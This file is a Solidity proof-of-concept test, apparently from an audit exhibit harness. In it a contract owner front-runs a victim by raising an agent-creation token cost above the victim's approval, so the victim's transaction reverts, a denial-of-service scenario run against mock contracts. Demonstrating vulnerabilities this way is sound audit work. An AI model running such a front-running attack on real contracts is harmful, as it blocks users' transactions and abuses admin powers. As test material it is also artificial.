// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9109_L03_r2 is ExhibitHarness {
    address victim;
    address attacker;

    function exploit() internal override {
        victim = vm.addr(0xB0B);
        attacker = vm.addr(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);
        _impact("dos_blocked", 1);

        // Setup: add payment token, set initial cost, transfer ownership to attacker
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.transferOwnership(attacker);

        // Victim gets tokens and approves blueprint for 200e18 (bounded, non-unlimited)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 200e18);

        // Probe before: victim creates agent with fresh projectId1 at cost 100e18
        bytes32 projectId1 = keccak256("project1");
        bytes memory data1 = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            projectId1,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );
        vm.prank(victim);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), data1);
        assertTrue(okBefore, "before probe failed");

        // Attack: owner (attacker) raises cost above victim's bounded approval
        vm.prank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 300e18);

        // Probe after: fresh projectId2, victim's tx should revert on allowance
        bytes32 projectId2 = keccak256("project2");
        bytes memory data2 = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithToken(bytes32,string,address,string,address)")),
            projectId2,
            "proposal",
            address(0),
            "server",
            address(mockToken)
        );
        vm.prank(victim);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), data2);
        assertFalse(okAfter, "after probe should revert");
    }
}
